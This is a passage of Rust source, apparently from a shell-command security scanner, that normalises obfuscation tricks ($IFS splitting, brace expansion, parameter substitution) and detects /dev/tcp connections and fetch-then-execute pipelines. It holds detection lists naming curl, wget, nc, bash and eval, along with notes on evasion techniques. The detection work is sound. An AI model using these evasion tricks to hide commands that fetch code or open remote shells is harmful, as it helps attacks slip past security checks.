    // as continuing the previous line's command; normalize harmless leading `\` on a new line.
    if text.contains("\n\\") {
        let mut out = String::with_capacity(text.len());
        for (idx, line) in text.split('\n').enumerate() {
            if idx > 0 {
                out.push('\n');
            }
            if let Some(rest) = line.strip_prefix('\\')
                && rest.as_bytes().first().is_some_and(u8::is_ascii_alphabetic)
            {
                out.push_str(rest);
            } else {
                out.push_str(line);
            }
        }
        text = out;
    }

    // 1. `$IFS` / `${IFS}` (with optional glued `$9`) -> space
    if text.contains("$IFS") || text.contains("${IFS}") {
        let mut out = String::with_capacity(text.len());
        let bytes = text.as_bytes();
        let mut i = 0;
        let mut replaced = false;
        while i < bytes.len() {
            if text[i..].starts_with("${IFS}") {
                out.push(' ');
                i += 6;
                replaced = true;
                if i + 1 < bytes.len() && bytes[i] == b'$' && bytes[i + 1].is_ascii_digit() {
                    i += 2;
                }
                continue;
            }
            if text[i..].starts_with("$IFS")
                && (i + 4 >= bytes.len() || !bytes[i + 4].is_ascii_alphanumeric())
            {
                out.push(' ');
                i += 4;
                replaced = true;
                if i + 1 < bytes.len() && bytes[i] == b'$' && bytes[i + 1].is_ascii_digit() {
                    i += 2;
                }
                continue;
            }
            let ch = text[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
        if replaced {
            obf.push(ObfuscationKind::IfsSplit);
            text = out;
        }
    }

    // 2. Single-level Bash brace command expansion: `{curl,-s,http://...}` -> `curl -s http://...`
    if text.contains('{') && text.contains(',') {
        let mut out = String::with_capacity(text.len());
        let bytes = text.as_bytes();
        let n = bytes.len();
        let mut i = 0;
        let mut expanded = false;
        while i < n {
            if bytes[i] == b'{' && (i == 0 || bytes[i - 1] != b'$') {
                if let Some(rel_close) = text[i + 1..].find('}') {
                    let inner = &text[i + 1..i + 1 + rel_close];
                    if inner.contains(',')
                        && !inner.contains('{')
                        && !inner.contains('\n')
                        && !inner.contains(char::is_whitespace)
                    {
                        let first = inner.split(',').next().unwrap_or("").to_ascii_lowercase();
                        let first_base = first.rsplit('/').next().unwrap_or(&first);
                        if matches!(
                            first_base,
                            "curl" | "wget" | "sh" | "bash" | "zsh" | "dash" | "python"
                                | "python3" | "perl" | "ruby" | "php" | "nc" | "ncat" | "base64"
                                | "xxd" | "aria2c" | "axel"
                        ) {
                            let parts: Vec<&str> =
                                inner.split(',').filter(|p| !p.is_empty()).collect();
                            out.push_str(&parts.join(" "));
                            expanded = true;
                            i += rel_close + 2;
                            continue;
                        }
                    }
                }
            }
            let ch = text[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
        if expanded {
            obf.push(ObfuscationKind::BraceExpansion);
            text = out;
        }
    }

    text
}

fn parse_dev_tcp_path(path: &str) -> Option<(String, String)> {
    let low = path.to_ascii_lowercase();
    let rest = low
        .strip_prefix("/dev/tcp/")
        .or_else(|| low.strip_prefix("/dev/udp/"))?;
    let (host, port_part) = rest.split_once('/')?;
    let port: String = port_part.chars().take_while(|c| c.is_ascii_digit()).collect();
    if port.is_empty() || is_local_host(host) {
        return None;
    }
    Some((host.to_string(), port))
}

fn find_dev_tcp_in_raw(raw: &str) -> Option<(String, String)> {
    let low = raw.to_ascii_lowercase();
    for prefix in ["/dev/tcp/", "/dev/udp/"] {
        if let Some(pos) = low.find(prefix) {
            let candidate = low[pos..]
                .split(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '\'' | '"'))
                .next()
                .unwrap_or("");
            if let Some(res) = parse_dev_tcp_path(candidate) {
                return Some(res);
            }
        }
    }
    None
}

/// Safety-net heuristic for a pipeline stage after a `Fetch` when no `Run` effect was emitted.
/// Ignores known data-only invocations (`bash scripts/foo.sh`, `python3 parse.py`, `perl -ne '...'`,
/// `sh -c 'jq .'`), firing only when a shell/eval/xargs command appears without a provable link.
fn stage_looks_like_unlinked_exec_sink(stage_low: &str) -> bool {
    let trimmed = stage_low.trim();
    if trimmed.is_empty() {
        return false;
    }
    let words: Vec<&str> = trimmed
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '_' && c != '-' && c != '/' && c != '.')
        .filter(|w| !w.is_empty())
        .collect();
    if words.is_empty() {
        return false;
    }
    let first_base = words[0].rsplit('/').next().unwrap_or(words[0]);
    // If the stage IS a direct known interpreter call that our lowerer already proved uses stdin as
    // DATA (`bash scripts/sum.sh`, `python3 parse.py`, `node format.js`, `perl -ne 'print'`), do not
    // flag it as a missed link!
    if matches!(
        first_base,
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "python" | "python2" | "python3" | "node" | "perl"
            | "ruby" | "php"
    ) {
        // Check if it was a `-c 'jq .'` non-exec shell wrapper or a local script/filter
        if words.len() > 1 {
            return false;
        }
    }
    words.iter().any(|w| {
        let b = w.rsplit('/').next().unwrap_or(w);
        matches!(b, "sh" | "bash" | "zsh" | "dash" | "ksh" | "eval" | "iex" | "xargs")
    })
}

/// Evaluate Bash parameter substitution `${var//pat/repl}` / `${var/pat/repl}` and substring
/// slicing `${var:offset[:len]}` against bound variables in `env`.
fn eval_bash_param_expansion(inner: &str, env: &EvalEnv) -> Option<EvalVal> {
    // 1. `${var//pat/repl}` (replace all) or `${var/pat/repl}` (replace first)
    if let Some((var, rest)) = inner.split_once("//") {
        let bound = env.get_var(var)?;
        let base = bound.text.as_deref()?;
        let (pat, repl) = rest.split_once('/').unwrap_or((rest, ""));
        if !pat.is_empty() && base.len() <= 16_384 && repl.len() <= 256 {
            let mut ev = EvalVal::literal(base.replace(pat, repl));
            ev.obfuscations = bound.obfuscations.clone();
            ev.push_obf(ObfuscationKind::StringReplace);
            return Some(ev);
        }
    } else if let Some((var, rest)) = inner.split_once('/')
        && !var.is_empty()
        && var.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
    {
        let bound = env.get_var(var)?;
        let base = bound.text.as_deref()?;
        let (pat, repl) = rest.split_once('/').unwrap_or((rest, ""));
        if !pat.is_empty() && base.len() <= 16_384 && repl.len() <= 256 {
            let mut ev = EvalVal::literal(base.replacen(pat, repl, 1));
            ev.obfuscations = bound.obfuscations.clone();
            ev.push_obf(ObfuscationKind::StringReplace);
            return Some(ev);
        }
    }

    // 2. `${var:offset}` or `${var:offset:len}` substring slice
    if let Some((var, slice_spec)) = inner.split_once(':')
        && !var.is_empty()
        && var.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
    {
        let bound = env.get_var(var)?;
        let base = bound.text.as_deref()?;
        let chars: Vec<char> = base.chars().collect();
        let total = chars.len() as isize;
        let (off_s, len_opt) = match slice_spec.split_once(':') {
            Some((a, b)) => (a.trim(), Some(b.trim())),
            None => (slice_spec.trim(), None),
        };
        let mut start = off_s.parse::<isize>().ok()?;
        if start < 0 {
            start = (total + start).max(0);
        }
        if start > total {
            start = total;
        }
        let end = match len_opt {
            None => total,
            Some(ls) => {
                let l = ls.parse::<isize>().ok()?;
                if l < 0 {
                    (total + l).max(start)
                } else {
                    (start + l).min(total)
                }
            }
        };
        let sliced: String = chars[start as usize..end as usize].iter().collect();
        let mut ev = EvalVal::literal(sliced);
        ev.obfuscations = bound.obfuscations.clone();
        ev.push_obf(ObfuscationKind::EnvVarSlice);
        return Some(ev);
    }

    None
}
